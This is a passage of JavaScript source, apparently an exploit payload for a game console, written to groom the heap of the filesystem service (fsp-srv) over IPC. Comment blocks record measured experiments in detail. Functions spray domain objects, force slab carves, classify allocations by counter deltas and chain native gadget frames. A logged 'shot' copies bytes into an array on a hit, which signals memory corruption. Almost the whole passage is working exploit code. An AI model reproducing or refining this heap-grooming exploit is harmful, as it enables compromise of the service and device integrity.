    (SHORT_ENTRY_DRAIN ? SHORT_ENTRY_DRAIN_FLOOR_BYTES : EARLY_ENTRY_DRAIN_FLOOR_BYTES) :
    ENTRY_DRAIN_FLOOR_BYTES;
/*
 * The deep-entry retry, measured by the resend cure (ALLOC-56: a deep refusal at 17:58:40
 * crossed at 145 lights one resend later on the same boot). The cure's first measured agent
 * was the game's catch-up storm, the one incinerator the payload cannot be -- every close of
 * ours returns. That agent is sufficient, not necessary: log 203544 cured a 442-light crest
 * refusal with the eat at zero seconds and the counter flat throughout, the re-drain crossing
 * at 64 against a head the closes had put back on the server's own cadence (ALLOC-70), and
 * the idle menu offers no storm at all (204 s of freeze ate nothing, the probe below). The
 * order the logs taught: the closes' returns land in the FS's batch pass (~5 s after
 * the closes, not with them), and the storm can only eat what has LANDED -- the first
 * attempt (log 175608) ran its storm while the chunks were still in flight and re-froze
 * exactly when they landed, a kitchen swept before the food arrived. The sequence is:
 * unfreeze, poll until the counter climbs back (the landing's own signal), THEN give the
 * storm its seconds on the landed stock, then re-freeze and re-certify. The cure's measured
 * overlap ate ~230 chunks in ~2.5 s of post-landing time at ~100 a second; three seconds
 * bounds it. A refusal after the retry keeps the exit's advice -- that boot needs the
 * longer gap of a resend. Two cycles ride the lake's measured oscillation: the boots
 * around the drain's cap bounce past and under it on a ~minute period (logs 180410 to
 * 180638: deep, deep, a crossing at 200, deep again), and each cycle is one more
 * trough-shot.
 */
const EARLY_DEEP_RETRIES = 3;
/*
 * The deep retry is stood down for good: its trigger is "no front at all", which the drain no
 * longer produces because the drain is off (ALLOC-80), and the window carries the forage. The
 * constant stays so the cycle count in the dead path still reads, and `ENTRY_DRAIN` restores the
 * whole chain (retries included) if the drain ever comes back.
 */
const ENTRY_DEEP_RETRY_BUDGET = ENTRY_DRAIN ? EARLY_DEEP_RETRIES : 0;
/*
 * The storm window, off. Ten windows of three unfrozen seconds (four runs, 2026-12-10,
 * `logs/20261210-1115*` and `-1116*`) moved the counter by 0xC0 in total -- the counter's own
 * jitter, zero chunks. The idle menu does not eat, which is what the storm probe measured
 * across 204 s of freeze, and it kills the "the catch-up ate the landed stock" reading: the
 * 12:07 crossing at 159 was not the game's appetite. What the retry keeps is its close/reopen
 * cycle, which is what moves the crossing at all.
 *
 * Open: three seconds of game time with a net-zero counter can still CHURN (alloc and free
 * inside the window), and churn reshuffles the slab lists the front lands in. Cycle-1 crossings
 * read 2/5 with the window against 0/4 without, so the window may buy ordering rather than
 * space. Set it back above zero to test that; the counter line beside it says what it cost.
 */
const EARLY_DEEP_RETRY_EAT_MS = 0;
/*
 * The poll's bound: the recycled budget lands in the FS's batch pass, so the retry waits
 * on the counter, not on a blind timer (the lights=0 re-drains of logs 174801/174853 fired
 * with the budget still in flight). The threshold sits above the drain's floor by enough
 * room for a re-baked crossing to be eaten.
 */
const EARLY_DEEP_RETRY_RECOVER_BYTES = 0x200000;
const EARLY_DEEP_RETRY_POLL_MS = 12000;
const EARLY_DEEP_RETRY_POLL_STEP_MS = 500;
/*
 * The pause experiment (llm/RECHERCHE-COURSE-GROOMING.md section 6): freeze every nn::os game
 * thread for the late mix and the wave, so the class-51 arena stops refilling (~10 chunks/s,
 * STATE-30) and no page returns under P between the synchronizer and the shot. Off by default:
 * the run matrix benches one variable at a time, and the wave's churn line changes meaning
 * under the pause (it then measures our own transients, which is also the pause's proof).
 */
/*
 * The freeze, at arrival: the live game used to hand chunks back to the span class's free
 * list while the pipeline ran (>= 198 chunks across four boots, ALLOC-38 -- a cancel-unwind
 * story that predates the no-cancel protocol, ALLOC-44). Freezing before the entry drain
 * stops both directions: the drain measures the arrival depth frozen, the arena stays exactly
 * as empty as the drain leaves it, and the mix crosses against silence. The hang gamble was
 * accepted under this regime -- four occurrences, cause unknown, gates ruled out; a dead run
 * costs a reboot, a live one reaches the sweep.
 *
 * Currently OFF, and the experiment is closed on a measured negative: with the pause on, the
 * silence bench read ~0.0 lights/s across three runs (14 of 15 threads paused, the resistant
 * one refusing as always) and the window still bailed at 175/172 cached lights with no front --
 * identical to the unfrozen runs of the same day (ALLOC-74). The arena is silent when frozen,
 * so the supply the window fights was never the game's deposit; it is class stock a front does
 * not exhaust. The pause costs the hang gamble for zero measured effect, so it stays off until
 * a run has a reason to silence the arena that the counter can show. The bench below stays
 * armed: run live, it measures the game's own contribution as the control.
 */
const PAUSE_GAME_THREADS = false;
/*
 * The freeze lead, zeroed: the 1.5 s version bought the drain ~110 lights (139-157 against
 * 249) but handed the mix the resistant thread caught mid-unwind -- its frees kept landing
 * through the frozen pipeline and the mix burned 213-214 cached lights without a front
 * (ALLOC-39, two boots). Without the lead the same thread is caught mid-allocation and the
 * mix faces only ~74 chunks. The lead stays coded: re-arm it only with the resistant
 * thread handled (paused earlier or starved by priority), never to subsidize the drain.
 */
const FREEZE_LEAD_MS = 0;
/*
 * The silence bench: a frozen second with nothing of ours running says what the arena does on
 * its own. It answered its question and is OFF: under the pause it read ~0.0 lights/s on three
 * runs (ALLOC-74) and with the game live it read the same ~0.0 on six windows, so the menu
 * deposits nothing either way -- and the instrument can only see heap-level movement, not the
 * class stock that actually varies. It stays coded for a regime where a deposit is plausible
 * (a save load, an in-game session), where its two windows would tell a one-shot settlement
 * from a sustained flow; armed here it costs 1.5 s of construction and measures nothing.
 */
const SILENCE_BENCH = false;
const SILENCE_BENCH_WINDOWS_MS = [500, 1000];

/*
 * The attribution probe: a non-destructive span-inventory measurement. It opens lights one
 * at a time with a sample around each, counts the cached serves until the first front, then
 * closes everything it opened in LIFO order -- the inventory returns, so consecutive probes
 * measure the same baseline plus each step's own production, and the deltas between them
 * attribute the refill. Run it unfrozen (PAUSE_GAME_THREADS=false): the live game's
 * contribution at the menu is measured-nil (2026-12-09, -0xA0 over 6 s) against the ~90
 * chunks under investigation, and an unfrozen probe run carries no long-freeze risk. The
 * before-mix probe runs at cap 130 to read the full inventory the mix faces; the between-step
 * probes cap at 24 because their question is the order of magnitude, not the exact count.
 */
/* The echo curve was read (2026-12-09, ALLOC-47): the lag is sub-second, the growth
 * continuous -- the re-drain died by measurement, and the admission question goes to the
 * drain's crossing count instead. The probes stay available for the next diagnostic. */
const INVENTORY_PROBE = false;
const INVENTORY_PROBE_STEP_CAP = 24;
const INVENTORY_PROBE_MIX_CAP = 130;
const INVENTORY_PROBE_HOLE_CAP = 130;
/*
 * Apply the release ourselves (section 6.3): instead of yielding 60 ms so the game's traffic
 * triggers the parked page's return, open class-2 chunks until the counter reads the page
 * back, then close them. The return is demand-deferred, not slow (ALLOC-14, ALLOC-20), so any
 * page-hungry allocation applies it and ours qualify. The same reading gates the shot: no
 * page back inside the bound means the release failed and the wave is skipped.
 */
const ADAPTIVE_RELEASE_KICK = true;
/* The apply loop's budget: bursts of 4 opens, 24 at most. The 6a release gave 7 chunks back
 * to the class-2 freelist, and a few more cover whatever consumed them since. */
const RELEASE_APPLY_BURST = 4;
const RELEASE_APPLY_MAX_OPENS = 24;
/* The applied page's signature: one 0x1000 page minus at most 24 held chunks of 0x20. */
const RELEASE_APPLY_JUMP_BYTES = 0xD00;
/*
 * The hold population. cmd 2 costs 0x1B48 and a session holds 499 of them (measured, the
 * 500th fails with 0xdbdabe02); 480 leaves margin. The commit's own block cache has to stay
 * free across the wave, because its 64 dirty blocks are 1 MiB of page cache: 256 pages.
 */
const BULK_OBJECT_BYTES = 0x1B48;
const BULK_OBJECT_LIMIT = 480;
/*
 * What the pipeline still needs after the hold, in pages. Measured three times: 8 pages and
 * the reservation burst dies at its 1068th object (0xdf9aba02), 91 pages and it dies at its
 * 2184th (0xdbdaba02) even though 46 pages were still free, because those pages are not
 * available to the class that wants them. 256 is the smallest value that has carried the
 * whole pipeline, and the hold it allows is the reference's own saturation scale.
 *
 * 324 covered the 84-87 lights needs of the console-reboot boots, then 420 the 130-light
 * crossing of the first game-only-reboot run -- but the tail-420 boots still floor-stopped
 * at ~135: the fresh game's boot storm puts back 100-150+ chunks during the pipeline, and
 * the budget sits inside that distribution (measured 2026-12-09: one crossing at 130, two
 * floor-stops past 135). 480 attacks the storm twice at once: +87 lights of mix budget,
 * and a hold ~1.3 s shorter (each kept light is one the hold no longer opens at 13.5 ms of
 * serialized work), so the storm has less pipeline to refill. The hold stays positive on
 * the shallowest boot measured (~77 lights) and the wave's floors are untouched.
 */
const GROOM_TAIL_PAGES = 480;
/*
 * 324 measured 2026-12-09: the frozen mix's need is the 6r return (~72 chunks, ours) plus the
 * game's in-flight tail at freeze time (0 when the menu was waited out, ~30-40 when not,
 * STATE-32/STATE-34). At 292 the unwaited regime sat exactly on the budget (104 needed against
 * ~105); the extra 32 pages buy the mix ~18 more lights without touching the wave's safety
 * floors, and the hold opens fewer lights for it, which shortens the frozen window.
 */
/* Below this the pipeline cannot finish; the hold stops the run instead of starving it. */
const GROOM_FLOOR_BYTES = 0x8000;
/* The fork hands back seven class-2 chunks between reserving the page and opening the span. */
const TARGET_PARKING_RELEASE = 7;
const MEMORY_REPORT_CMD = 1009;
const CMIF_MAGIC = 0x49434653;
const SFCO_MAGIC = 0x4F434653;
const COUNTER_COUNT = 16;
const COUNTER_BYTES = COUNTER_COUNT * 8;
const FREE_COUNTER_INDEX = 5;
const DOMAIN_HEADER = 0x10;
const DOMAIN_BOX = 0x20;
const DOMAIN_RESULT = 0x28;
const DOMAIN_OBJECT = 0x30;
/*
 * The boot settle, before anything reads the heap: 500 ms lets the first frames after the
 * loader's answer pass before the first read. Raise it to 1000 on a boot whose first read
 * still lands mid-frame.
 */
const START_DELAY_MS = 500;

export async function run() {
    /* The visual patch, the same line the main payload runs: one styled log surface on the
     * console screen instead of the loader's own overflow, and a log that returns a display
     * frame so an awaited big-stage line paints before the pipeline continues. Production
     * clears the screen only in bench mode; this probe keeps the same default. */
    installLoaderLogPatch();

    if (START_DELAY_MS > 0) {
        await log("Start delay: " + START_DELAY_MS + " ms");
        await waitMs(START_DELAY_MS);
    }

    await log("==============================");
    await log("Solver probe: construction and one shot at the floor aim");
    await log("==============================");
    await log("Scope: one ascending sweep per boot; the copy writes 0x13 bytes into the array on a hit.");

    const tracker = beginAllocationTracking();

    if (!tracker) {
        note("FATAL: could not initialize allocation tracking.");
        return;
    }

    let readerSession = 0;

    try {
        readerSession = openFspSession();

        if (!readerSession) {
            note("FATAL: could not open the counter session.");
            return;
        }

        liveSessions++;

        const packet = allocPage(PACKET_BYTES);

        if (!packet) {
            note("FATAL: could not allocate the packet buffer.");
            return;
        }

        note("setup: reader session and packet " + hex(packet));

        const arrival = sampleFree(readerSession, packet);

        if (!arrival.ok) {
            note("FATAL: arrival cmd 1009 " + arrival.stage + " (" + arrival.detail + ")");
            return;
        }

        /*
         * E1, arrival half: the U-curve anchor. The entry depth is a function of the time
         * spent at the menu (deep right at boot while the aftermath allocates, shallow at
         * ~1-2 minutes once it has drained, deep again past ~5 minutes when a periodic actor
         * refills -- ALLOC-29's two points were the flanks, tonight's runs mapped the
         * trough). The c-pair logged at arrival says which flank the send landed on; the
         * gate below then hunts the trough on a schedule instead of the operator's
         * watch.
         */
        note("arrival free=" + hex(arrival.free) +
            " c4=" + hex(arrival.counters[4]) +
            " c7=" + hex(arrival.counters[7]));
        note("oracle a: " + arrival.counters.map(value => hex(value)).join(" "));

        /*
         * The arrival-regime advisory, from the same vector before the settle clears it.
         * Arrival c7 tracks the boot's depth band on every instrumented run: 0x6-0x8 read
         * entries 71-89, 0x9-0xa read 188-293, 0x10+ read 372 (2026-12-09). The 0xb-0xd band
         * is noisy -- 0xc-0xd read 27-37 while 0xb read 19 to 117 -- so the note is advisory
         * only: it predicts, the entry drain decides, and each run logs the pair that will
         * one day justify a hard gate.
         */
        const arrivalC7 = Number(arrival.counters[7]);
        let arrivalRegime;

        if (arrivalC7 <= 0x8) {
            arrivalRegime = "shallow-likely";
        } else if (arrivalC7 >= 0x10) {
            arrivalRegime = "deep-likely";
        } else {
            arrivalRegime = "noisy band";
        }

        note("arrival regime: c7=" + hex(arrivalC7) + " " + arrivalRegime);

        /*
         * E2: the pause experiment's ground. Gated on the experiment itself: with the pause
         * disarmed the enumeration would spend svc traffic between the oracle anchors and
         * dirty the settled vector with our own transients. The findings already carry the
         * qualified thread list; the diagnostics come back with the pause.
         */
        if (PAUSE_GAME_THREADS) {
            describePausePrimitives();
        }

        /*
         * The trough gate, disabled for the save-settle protocol: the operator's settle
         * timing is the controlled variable now, and a payload-side wait would sit on top
         * of it. With the flag back on, the loop only waits out the arrival burst -- quiet
         * polls never said shallow (the 092008 boot was silent ten seconds and still deep).
         */
        let troughLaunched = false;

        if (!TROUGH_GATE_ENABLED) {
            note("trough gate disabled: the operator's settle timing is the protocol; the drain is the level oracle");
        } else {
            let troughC7 = Number(arrival.counters[7]);
            let troughPolls = 0;
            let troughQuietPolls = 0;

            while (!troughLaunched && troughPolls * TROUGH_POLL_MS < TROUGH_WAIT_MAX_MS) {
                await waitMs(TROUGH_POLL_MS);
                troughPolls++;

                const tick = sampleFree(readerSession, packet);

                if (tick.ok) {
                    troughC7 = Number(tick.counters[7]);
                }

                if (tick.ok && troughC7 <= TROUGH_LAUNCH_C7_MAX) {
                    troughQuietPolls++;
                } else {
                    troughQuietPolls = 0;
                }

                if (tick.ok && troughQuietPolls >= TROUGH_QUIET_POLLS) {
                    note("trough gate: c7=" + hex(troughC7) + " free=" + hex(tick.free) +
                        " after " + (troughPolls * TROUGH_POLL_MS / 1000) + "s (" +
                        troughQuietPolls + "/" + TROUGH_QUIET_POLLS + " quiet polls), launching");
                    troughLaunched = true;
                } else if (troughPolls % (TROUGH_LOG_EVERY_MS / TROUGH_POLL_MS) === 0) {
                    note("trough wait " + (troughPolls * TROUGH_POLL_MS / 1000) + "s: c7=" +
                        hex(troughC7) + " free=" + hex(tick.ok ? tick.free : 0) +
                        " quiet=" + troughQuietPolls + "/" + TROUGH_QUIET_POLLS +
                        (tick.ok ? "" : " sample failed " + tick.stage));
                }
            }

            if (!troughLaunched) {
                note("trough wait ended at " + (TROUGH_WAIT_MAX_MS / 1000) + "s with c7=" +
                    hex(troughC7) + "; launching anyway, the floors will guard a deep boot");
            }
        }

        const entry = sampleFree(readerSession, packet);

        if (!entry.ok) {
            note("FATAL: entry cmd 1009 " + entry.stage + " (" + entry.detail + ")");
            return;
        }

        note("entry free=" + hex(entry.free) +
            " expected page charge=" + hex(EXPECTED_PAGE_BYTES));

        /*
         * E1, settled half: the same pair after the settle, next to the arrival line. The
         * difference between the two is the settle's whole visible effect on the game's
         * state; the entry drain's crossing a few seconds later is its verdict.
         */
        note("settled state: c4=" + hex(entry.counters[4]) +
            " c7=" + hex(entry.counters[7]));
        note("oracle s: " + entry.counters.map(value => hex(value)).join(" "));

        /*
         * Chaining runs is what this guard is for: the heap hands its pages back late, so a
         * probe started too soon measures a state no construction can be derived from.
         */
        if (entry.free < ENTRY_FREE_MIN) {
            const settled = await reconcileHeap(readerSession, packet, ENTRY_FREE_MIN);

            if (!settled.ok) {
                note("FATAL: entry heap not recovered, free=" + hex(settled.free) +
                    " below " + hex(ENTRY_FREE_MIN) + " after " + settled.attempts +
                    " attempts, curve=" + curveText(settled) + "; reboot the console.");
                return;
            }

            note("entry heap recovered before the construction: free=" + hex(settled.free) +
                " after " + settled.attempts + " attempts, curve=" + curveText(settled));
        }

        await runGroomingPipeline(readerSession, packet);
    } finally {
        if (readerSession) {
            closeHandle(readerSession);
        }

        freeTrackedAllocations(tracker);
        endAllocationTracking(tracker);
        await log("Cleanup complete.");
    }
}

/*
 * Fire and forget: the diagnostics never wait for their frame. `log` yields the JS thread to
 * the game loop, so an awaited line costs one display frame at the best of times and whole
 * seconds inside a starved catch-up (STATE-33, log 191055: the awaited drain summary became
 * a 6.5 s yield while the deep boot's storm ran). The wave's own window is the hard rule --
 * one awaited line between the commit going in flight and the guards' release pushed the
 * release past a 14 ms commit and made the guards serialise -- and the retry dance keeps it.
 * The big-stage lines (the step summaries and the phase verdicts) DO wait: one rendered
 * frame each, between phases, under the quiet freeze, so the operator watches the pipeline
 * progress line by line.
 */
function note(text) {
    const pending = log(text);

    if (pending && typeof pending.catch === "function") {
        pending.catch(() => {});
    }
}

/*
 * Wait for the pages the run held to come back. Closing does not return them and the counter
 * never sees them leave, but between two runs the whole heap does return, so the release is
 * deferred rather than refused. Chaining probes without a reboot depends on this, so it is
 * measured instead of assumed: read, sleep, read again, and report what came back.
 */
/* The recovery curve as a comma-separated list of hex values, for the log only. */
function curveText(result) {
    return (result && result.curve ? result.curve : []).map(value => hex(value)).join(",");
}

async function reconcileHeap(readerSession, packet, expectedFree) {
    let last = sampleFree(readerSession, packet);

    const curve = [last.ok ? last.free : 0];

    for (let attempt = 0; attempt < RECOVERY_ATTEMPTS; attempt++) {
        if (last.ok && last.free >= expectedFree) {
            return {ok: true, free: last.free, attempts: attempt, expectedFree, curve};
        }

        await waitMs(RECOVERY_MS);
        last = sampleFree(readerSession, packet);

        if ((attempt + 1) % RECOVERY_LOG_EVERY === 0) {
            curve.push(last.ok ? last.free : 0);
        }
    }

    if (last.ok) {
        curve.push(last.free);
    }

    return {
        ok: false, free: last.ok ? last.free : 0,
        attempts: RECOVERY_ATTEMPTS, expectedFree, curve
    };
}

/*
 * Force the path class to carve a fresh page, right before the target span opens. Opening a
 * file runs the same 0x301 normaliser a rename does, so six of them occupy whatever the old
 * slab still had free; the absent-path getentry then asks once more, and that request is the
 * one that carves. Sent in the flat form on a save clone, the shape that answered 0x202 here.
 */
function spawnPathSlab(packet, source) {
    const mount = getMountHandle("save");
    const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!handle) {
        return "no-session";
    }

    writeStr(source, WAVE_DIR + "/slab");

    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    applyCmifContext(packet, 9);

    const transport = Number(sendIPC(handle, packet)) >>> 0;
    const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : transport;

    closeHandle(handle);

    return "result=" + hex(result);
}

/*
 * A throwaway rename, to leave the class-42 bins with a free chunk. The run anchor needs the
 * front's path scratch to be served from a live chunk: if the class-42 list is empty, the
 * scratch asks the buddy for one page and splits the three-page run before the class-51 array
 * can take it. The rename holds its object and its path copy (two class-42 chunks) for the
 * handler, then frees them; a failed rename is the cheapest form because the chunks are still
 * allocated and released. Run it while the run is held, never after the anchor's close.
 */
function topUpClass42(packet, label) {
    const mount = getMountHandle("save");
    const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!handle) {
        return "no-session";
    }

    const source = allocPage(PATH_BYTES + 0x100);
    const destination = allocPage(PATH_BYTES + 0x100);

    if (!source || !destination) {
        closeHandle(handle);
        return "no-buffer";
    }

    writeStr(source, normalizedPath(WAVE_DIR + "/topup", PATH_CHARS));
    writeStr(destination, normalizedPath(WAVE_DIR + "/topupx", PATH_CHARS));
    buildGuardPacket(packet, source, destination);

    const transport = Number(sendIPC(handle, packet)) >>> 0;
    const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : transport;

    closeHandle(handle);

    return label + "=result:" + hex(result);
}

/*
 * What one target allocation did to the counter. A span still cached in its bin charges the
 * object's own chunks, about 0x1B30; a span carved from the page heap charges those chunks and
 * the pages with them. Only the second one is a block that starts where the frontier was, so
 * only the second one can be the block sitting directly above the path slab -- and reading the
 * counter after every target is the only way to know which allocation that was. Without it, a
 * hit on any other target reads as a miss.
 */
function classifyTargetCost(delta, expected) {
    if (delta === null) {
        return "?";
    }

    if (delta >= expected + 0x800) {
        return "front";
    }

    if (delta <= expected + 0x200) {
        return "cached";
    }

    return "between";
}

/* The serve verdict in words: what the open's counter delta says about the chunk it took. */
function describeServeCost(cost) {
    if (cost === "front") {
        return "carved a fresh page";
    }

    if (cost === "between") {
        return "more than a chunk, less than a page";
    }

    if (cost === "cached") {
        return "came from the cache";
    }

    return "the counter was unreadable";
}

/*
 * The late phase mix, as an instrument: open lights one at a time, each delta sampled and
 * classified, and stop at the first one that charges pages ("front") -- the span class's
 * boundary, crossed while the hole is the only free run below the wave's slack. A light that
 * reads "cached" came from the class's current-span remainder; one that reads "front"
 * carved the fresh span. The mix never opens the light that would land under the free
 * floor: the service freezes below its working room (measured 2026-12-08).
 */
/*
 * One domain-open request template at `slot`: the outer domain header at +0x10 carries the
 * root object, the inner SFCI magic sits at +0x20 and the command at +0x28. `command` is the
 * only word the callers vary: 2 for a light, 200 for the victim, 400 for a class-2 object.
 */
function buildDomainOpenTemplate(slot, root, command) {
    prepPacket(slot, 4, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(slot + 0x12n, 16n);
}

/*
 * One batch's light templates: sixty-four opens on the arena root, one per 0x80 slot, the same
 * grid the commit's write table uses. Sixty-four is the frame's own limit, not a round number:
 * every light costs four steps and buildRawFrame holds one result slot per step, 256 of them,
 * before the table area takes over at 0x1000.
 */
function buildLightTemplates(base, root) {
    for (let index = 0; index < COARSE_BATCH_LIGHTS; index++) {
        buildDomainOpenTemplate(base + BigInt(index * LIGHT_TEMPLATE_STRIDE), root, LIGHT_CMD);
    }
}

/*
 * The batch frame, on the commit's own law: every send goes through ONE aligned working
 * packet, restored from its template before each send, and the reply's object id and result
 * word are copied out to a result slot before the next send overwrites them. The first
 * batched design sent from sixty-four distinct 0x80 slots and only the slot at the page's
 * base ever answered (measured twice, 2026-12-08: 2/64 then 1/341, the failed slots still
 * holding their request): the send dispatcher wants its buffer page-aligned, and the
 * commit's writes have always passed through one dedicated packet for that reason. The
 * restore step also kills the stale-reply ambiguity: a failed send leaves the working
 * packet holding the restored request, so the captured result word reads zero and the
 * captured id reads zero, and the parse can tell a failure from a success.
 */
function makeBatchOpenWorker(working, templates, results, scheduling, count) {
    const steps = [];

    for (let index = 0; index < count; index++) {
        const template = templates + BigInt(index * LIGHT_TEMPLATE_STRIDE);
        const idSlot = results + BigInt(index * 16);
        const resultSlot = results + BigInt(index * 16 + 8);

        steps.push({fn: GADGET_MEMCPY,
            args: [working, template, BigInt(LIGHT_TEMPLATE_STRIDE), 0n]});
        steps.push(waveSend(working));
        steps.push({fn: GADGET_MEMCPY,
            args: [idSlot, working + BigInt(DOMAIN_OBJECT), 8n, 0n]});
        steps.push({fn: GADGET_MEMCPY,
            args: [resultSlot, working + BigInt(DOMAIN_RESULT), 8n, 0n]});
    }

    const sends = steps
        .map((step, index) => (step.fn === IPC_SEND_DISPATCHER ? index : -1))
        .filter(index => index >= 0);

    return makeWaveWorker(steps, sends, scheduling);
}

/*
 * Parse one result slot: the frame captured the reply's object id and result word after
 * the send, and a failed send leaves both zero because the restore step rewrote the
 * working packet into a pristine request.
 */
function parseLightResult(results, index) {
    const objectId = Number(read64(results + BigInt(index * 16))) >>> 0;
    const result = Number(read64(results + BigInt(index * 16 + 8))) >>> 0;

    return {ok: result === 0 && objectId !== 0, object: objectId, result};
}

/*
 * The reservation group, on the commit's law: the session, the conversion, the root copy and
 * the wrap stay on the payload thread (they carry the group's identity), but the fifty-nine
 * cmd-1200 opens run in one native frame -- restore the template, send, capture the reply's
 * id and result -- the light batch's exact shape with 1200 in the command word. The serial
 * version cost ~5.2 s for eight groups (472 opens at ~10 ms each, 2026-12-09), and that
 * window is where the resistant thread deposits its whole unwind stock into the span cache
 * (ALLOC-40). The counters bracket tightens around the frame: the delta check now measures
 * twenty milliseconds of game movement instead of the serial version's six hundred, so a
 * foreign allocation lands inside it far less often. The frame drops the serial parse's
 * objectCount word (a slot counts on a zero result and a nonzero id); the exact
 * count-times-208 delta still rejects any phantom group.
 */
async function openReservationGroupNative(readerSession, pktBuf, count, scheduling,
                                          working, templates, results, waitBuf) {
    const expectedAllocation = count * 208;
    const maxGroupAttempts = 3;

    for (let attempt = 1; attempt <= maxGroupAttempts; attempt++) {
        const sessionHandle = openFspSession();

        if (!sessionHandle) {
            return {ok: false, error: "open fsp-srv"};
        }

        prepPacket(pktBuf, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);
        sendIPC(sessionHandle, pktBuf);
        const converted = cmifReply(pktBuf);
        const rootObj = converted.result === 0
            ? (Number(read32(pktBuf + BigInt(converted.data))) >>> 0) : 0;

        if (!rootObj) {
            closeHandle(sessionHandle);
            return {ok: false, error: "ConvertToDomain SFCO=" + hex(converted.result)};
        }

        prepPacket(pktBuf, 5, 9, [[16, CMIF_MAGIC], [24, 1], [32, rootObj]]);
        sendIPC(sessionHandle, pktBuf);
        const copiedRoot = cmifReply(pktBuf);
        const rootCopy = copiedRoot.result === 0 && copiedRoot.moves.length
            ? copiedRoot.moves[0] : 0;

        if (!rootCopy) {
            closeHandle(sessionHandle);
            return {ok: false, error: "CopyFromCurrentDomain SFCO=" + hex(copiedRoot.result)};
        }

        for (let index = 0; index < count; index++) {
            const slot = templates + BigInt(index * LIGHT_TEMPLATE_STRIDE);

            prepPacket(slot, 4, 12, [
                [16, 1], [18, 0x10], [20, rootObj],
                [32, CMIF_MAGIC], [40, 1200]
            ]);
            write16(slot + 0x12n, 16n);
        }

        const before = readAllocationCounters(readerSession, pktBuf);

        if (before === null) {
            closeHandle(rootCopy);
            closeHandle(sessionHandle);
            return {ok: false, error: "allocation counters unavailable before reservations",
                attempts: attempt};
        }

        const worker = makeBatchOpenWorker(working, templates, results,
                                           waveScheduling(scheduling, 0), count);
        const launched = launchWaveWorker(worker, sessionHandle);
        const joined = Number(waitRawThread(launched.handle, 2000000000n, waitBuf)) >>> 0;

        /*
         * The result slots are our own memory: even a frame that never joined holds every
         * reply it already captured, so the parse closes what opened instead of leaking it
         * to the session's death.
         */
        const ids = [];
        const failures = [];

        for (let index = 0; index < count; index++) {
            const slot = parseLightResult(results, index);

            if (slot.ok) {
                ids.push(slot.object);
            } else if (failures.length < 4) {
                failures.push("#" + index + ":sfco=" + hex(slot.result) +
                    ",id=" + hex(slot.object));
            }
        }

        const held = readAllocationCounters(readerSession, pktBuf);
        const allocationDelta = before !== null && held !== null ? before[5] - held[5] : null;
        const complete = joined === 0 && ids.length === count && failures.length === 0;
        const countersAvailable = before !== null && held !== null;

        if (!complete || !countersAvailable) {
            closeUnwrappedReservationGroup(sessionHandle, rootCopy, ids, pktBuf);

            if (!complete && attempt < maxGroupAttempts) {
                continue;
            }

            let error;

            if (joined !== 0) {
                error = "the group frame did not join, rc=" + hex(joined);
            } else if (ids.length !== count || failures.length !== 0) {
                error = "frame reservations=" + ids.length + "/" + count +
                    " failures=" + failures.length + " after " + attempt + " attempts";
            } else {
                error = "allocation counters unavailable";
            }

            return {ok: false, error,
                reserved: ids.length, failures, before, held, allocationDelta,
                attempts: attempt};
        }

        if (allocationDelta !== expectedAllocation) {
            const allocationError = "allocation delta=" + hex(allocationDelta) +
                " expected=" + hex(expectedAllocation);
            closeUnwrappedReservationGroup(sessionHandle, rootCopy, ids, pktBuf);

            if (attempt < maxGroupAttempts) {
                continue;
            }

            return {ok: false, error: allocationError + " after " + attempt + " attempts",
                reserved: ids.length, failures, before, held, allocationDelta,
                attempts: attempt};
        }

        /* Wrap the group only once it has passed both validations unwrapped. */
        prepPacket(pktBuf, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);
        sendIPC(sessionHandle, pktBuf);
        const wrapped = cmifReply(pktBuf);
        const outer = wrapped.result === 0
            ? (Number(read32(pktBuf + BigInt(wrapped.data))) >>> 0) : 0;

        if (!outer) {
            closeUnwrappedReservationGroup(sessionHandle, rootCopy, ids, pktBuf);
            return {ok: false, error: "group wrap SFCO=" + hex(wrapped.result),
                reserved: ids.length, failures, before, held, allocationDelta,
                attempts: attempt};
        }

        return {ok: true, session: sessionHandle, root: rootObj, rootCopy, outer,
            reserved: ids.length, failures, before, held, allocationDelta, attempts: attempt};
    }

    return {ok: false, error: "reservation accounting retries exhausted"};
}

/* Close a parallel attempt's half-built groups: unwrapped sessions, ids only where parsed. */
function closePendingGroups(pending, pktBuf) {
    for (const group of pending) {
        closeUnwrappedReservationGroup(group.session, group.rootCopy, group.ids || [], pktBuf);
    }
}

/*
 * The eight groups, opened at once: each still gets its own session, conversion and root copy
 * (the identity work, serial and cheap), but the eight cmd-1200 frames launch together and
 * their sends overlap inside the server -- fsp-srv serves its sessions on separate threads or
 * it serializes them, and either way the wall time says which (the serial frames measured
 * 4.3 s, ALLOC-41). The counters bracket wraps ALL eight: per-group deltas would pollute each
 * other while the frames interleave, so one exact 472-times-208 check validates the whole
 * population and the per-slot parse still names every object that opened. Any failure closes
 * everything unwrapped and declines -- the caller's serial frames take over, so a server-side
 * concurrency cap cannot waste the run.
 */
async function openReservationGroupsNative(readerSession, pktBuf, count, order, scheduling) {
    const expectedAllocation = order * count * 208;
    const maxAttempts = 2;

    for (let attempt = 1; attempt <= maxAttempts; attempt++) {
        /* Phase A: the eight sessions, converted and copied, one row. */
        const pending = [];

        for (let index = 0; index < order; index++) {
            const sessionHandle = openFspSession();

            if (!sessionHandle) {
                closePendingGroups(pending, pktBuf);
                return {ok: false, error: "open fsp-srv at group " + index};
            }

            prepPacket(pktBuf, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);
            sendIPC(sessionHandle, pktBuf);
            const converted = cmifReply(pktBuf);
            const rootObj = converted.result === 0
                ? (Number(read32(pktBuf + BigInt(converted.data))) >>> 0) : 0;

            if (!rootObj) {
                closeHandle(sessionHandle);
                closePendingGroups(pending, pktBuf);
                return {ok: false, error: "ConvertToDomain SFCO=" + hex(converted.result) +
                    " at group " + index};
            }

            prepPacket(pktBuf, 5, 9, [[16, CMIF_MAGIC], [24, 1], [32, rootObj]]);
            sendIPC(sessionHandle, pktBuf);
